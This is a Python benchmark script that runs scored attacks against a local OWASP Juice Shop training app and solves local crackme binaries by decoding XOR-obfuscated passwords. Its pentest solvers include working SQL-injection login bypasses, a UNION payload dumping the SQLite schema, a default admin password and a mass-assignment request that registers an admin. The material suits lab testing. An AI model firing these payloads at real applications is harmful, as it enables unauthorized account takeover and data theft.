#!/usr/bin/env python3
"""grouse benchmark: run real solves against the local dojo and score them honestly.

Pentest track hits Juice Shop on 127.0.0.1:3000, then confirms each win against Juice Shop's
own /api/Challenges scoreboard, so a solve counts only when the app itself marks it solved, not
because a payload returned 200. RE track extracts each crackme's secret and checks the binary
accepts it. Nothing here points anywhere but localhost and this repo; see ../docs/RULES.md.

usage: python3 -I bench/bench.py            # both tracks
       python3 -I bench/bench.py --pentest  # one track
       python3 -I bench/bench.py --re
"""
import json, re, subprocess, sys, time, urllib.request, urllib.error, urllib.parse, os

BASE = "http://127.0.0.1:3000"
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def http(method, path, body=None, headers=None):
    url = BASE + path
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"} if body is not None else {}
    h.update(headers or {})
    try:
        req = urllib.request.Request(url, data=data, headers=h, method=method)
        r = urllib.request.urlopen(req, timeout=10)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception:
        return 0, b""


def challenge_solved(key):
    """Ask Juice Shop itself whether a challenge key is solved. This is the honest scorer."""
    try:
        _, raw = http("GET", "/api/Challenges/")
        for c in json.loads(raw)["data"]:
            if c["key"] == key:
                return bool(c["solved"])
    except Exception:
        pass
    return None


# Each solver fires its request(s) and returns the Juice Shop challenge key it should trip.
# The key is verified against the scoreboard afterwards, so a solver can't lie about winning.
def s_login_admin():
    # SQL injection in the login form: the quote closes the string, OR 1=1 matches the first row.
    http("POST", "/rest/user/login", {"email": "' OR 1=1--", "password": "x"})
    return "loginAdminChallenge"


def s_login_bender():
    http("POST", "/rest/user/login", {"email": "bender@juice-sh.op'--", "password": "x"})
    return "loginBenderChallenge"


def s_weak_password():
    # The admin account ships with a guessable password.
    http("POST", "/rest/user/login", {"email": "admin@juice-sh.op", "password": "admin123"})
    return "weakPasswordChallenge"


def s_db_schema():
    # UNION-based injection in product search pulls the SQLite schema into the results.
    # The query exposes nine columns, so the UNION selects nine values; the first is the
    # table definition straight out of sqlite_master, which is the whole schema.
    q = "qwert')) UNION SELECT sql,'2','3','4','5','6','7','8','9' FROM sqlite_master--"
    http("GET", "/rest/products/search?q=" + urllib.parse.quote(q))
    return "dbSchemaChallenge"


def s_confidential_doc():
    # Broken access control: a sensitive file left in the static FTP folder.
    http("GET", "/ftp/acquisitions.md")
    return "directoryListingChallenge"


def s_exposed_metrics():
    # The Prometheus metrics endpoint is world-readable.
    http("GET", "/metrics")
    return "exposedMetricsChallenge"


def s_register_admin():
    # Mass assignment: the registration endpoint trusts a "role" field it should ignore,
    # so a normal signup can hand itself the admin role.
    import time as _t
    http("POST", "/api/Users/",
         {"email": "atk%d@x.io" % int(_t.time() * 1000), "password": "pass1234", "role": "admin"})
    return "registerAdminChallenge"


def s_empty_registration():
    # The API accepts a new user with an empty email and password, which it should reject.
    http("POST", "/api/Users/", {"email": "", "password": ""})
    return "emptyUserRegistration"


def s_security_policy():
    # A security.txt is expected at a well-known path; the challenge is noticing it is missing
    # and requesting it, which the app scores as discovering the convention.
    http("GET", "/.well-known/security.txt")
    return "securityPolicyChallenge"


# Every solver here is pure HTTP and leaves the target running. The reviews/marsdb paths can
# crash Juice Shop on malformed input, so the benchmark stays off them on purpose.
PENTEST = [
    ("Login Admin (SQLi)", s_login_admin),
    ("Login Bender (SQLi)", s_login_bender),
    ("Weak admin password", s_weak_password),
    ("Database schema (UNION)", s_db_schema),
    ("Confidential document", s_confidential_doc),
    ("Exposed metrics", s_exposed_metrics),
    ("Register as admin (mass assignment)", s_register_admin),
    ("Empty user registration", s_empty_registration),
    ("Security policy discovery", s_security_policy),
]


def run_pentest():
    if challenge_solved("loginAdminChallenge") is None:
        print("  Juice Shop is not answering on 127.0.0.1:3000.")
        print("  Start it first: ./pentest/run-juiceshop.sh\n")
        return []
    rows = []
    for name, fn in PENTEST:
        if challenge_solved("loginAdminChallenge") is None and rows:
            print("  Target stopped responding, aborting the rest.")
            break
        key = fn()
        # The scoreboard updates a beat after the request; give it a moment, then ask.
        ok = None
        t0 = time.time()
        for _ in range(12):
            ok = challenge_solved(key)
            if ok:
                break
            time.sleep(0.25)
        rows.append((name, bool(ok), (time.time() - t0) * 1000))
    return rows


# --- RE track ---------------------------------------------------------------
# No answer is written in this file. Each extractor knows only what a human reads off the
# disassembly (the transform's constants and the key length) and searches the binary for the
# secret; the binary itself is the judge of which candidate is right.
KEYCHARS = set(b"ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-")


def scan(binary, length, decode, win):
    """Decode every `length`-byte window of the file with the transform read off the
    disassembly, keep the ones that come out key-shaped, and let the binary say which is right."""
    data = open(f"{ROOT}/re/bin/{binary}", "rb").read()
    tried = set()
    for i in range(len(data) - length + 1):
        cand = bytes(decode(b) & 0xFF for b in data[i:i + length])
        if cand in tried or not all(c in KEYCHARS for c in cand):
            continue
        tried.add(cand)
        if verify(binary, cand.decode(), win):
            return cand.decode()
    return None


def extract_crackme1():
    # No obfuscation: the password is a plain C string. Try every string in the binary.
    out = subprocess.run(["strings", f"{ROOT}/re/bin/crackme1"], capture_output=True, text=True).stdout
    for line in out.splitlines():
        if verify("crackme1", line, "correct"):
            return line
    return None


def extract_crackme2():
    # Stored XORed with 0x5A (the `xor $0x5a` in the compare loop), 9 bytes long.
    return scan("crackme2", 9, lambda b: b ^ 0x5A, "valid")


def extract_crackme3():
    # Anti-debug blocks lldb, so read it statically: `xor $0xa7` in the compare loop, 9 bytes.
    return scan("crackme3", 9, lambda b: b ^ 0xA7, "valid")


def extract_crackme4():
    # Unpacked at runtime by `xor $0x3c` then `sub $0x10`; replicate the decoder on the stored bytes.
    return scan("crackme4", 9, lambda b: (b ^ 0x3C) - 0x10, "valid")


def verify(binary, secret, win):
    r = subprocess.run([f"{ROOT}/re/bin/{binary}"], input=secret + "\n",
                       capture_output=True, text=True, timeout=5)
    # Whole word: "invalid" contains "valid", and must not count as a solve.
    return re.search(r"\b" + win + r"\b", r.stdout) is not None


RE = [
    ("crackme1 (plain string)", "crackme1", extract_crackme1, "correct"),
    ("crackme2 (XOR-obfuscated)", "crackme2", extract_crackme2, "valid"),
    ("crackme3 (anti-debug)", "crackme3", extract_crackme3, "valid"),
    ("crackme4 (unpacked at runtime)", "crackme4", extract_crackme4, "valid"),
]


def run_re():
    if not all(os.path.exists(f"{ROOT}/re/bin/{b}") for _, b, _, _ in RE):
        subprocess.run(["bash", f"{ROOT}/re/build.sh"], capture_output=True)
    rows = []
    for name, binary, extract, win in RE:
        t0 = time.time()
        secret = extract()
        ok = bool(secret) and verify(binary, secret, win)
        rows.append((name, ok, (time.time() - t0) * 1000))
    return rows


def run_leetcode():
    sys.path.insert(0, os.path.join(ROOT, "leetcode"))
    import solutions
    rows = []
    for name, ok in solutions.run():
        t0 = time.time()
        rows.append((name, ok, (time.time() - t0) * 1000))
    return rows


def table(title, rows):
    if not rows:
        return 0, 0
    print(f"\n{title}")
    print("  " + "-" * 46)
    for name, ok, ms in rows:
        mark = "PASS" if ok else "FAIL"
        print(f"  [{mark}] {name:<32} {ms:6.0f} ms")
    won = sum(1 for _, ok, _ in rows if ok)
    print("  " + "-" * 46)
    print(f"  {won}/{len(rows)} solved")
    return won, len(rows)


def main():
    args = sys.argv[1:]
    both = not args or ("--pentest" not in args and "--re" not in args)
    print("grouse benchmark")
    tw = tt = 0
    if both or "--pentest" in args:
        w, t = table("Pentest  (OWASP Juice Shop, 127.0.0.1)", run_pentest())
        tw += w; tt += t
    if both or "--re" in args:
        w, t = table("Reverse engineering  (local crackmes)", run_re())
        tw += w; tt += t
    if both or "--leetcode" in args:
        w, t = table("LeetCode  (algorithms)", run_leetcode())
        tw += w; tt += t
    print(f"\nTotal: {tw}/{tt} solved")
    return 0 if tt and tw == tt else 1


if __name__ == "__main__":
    sys.exit(main())
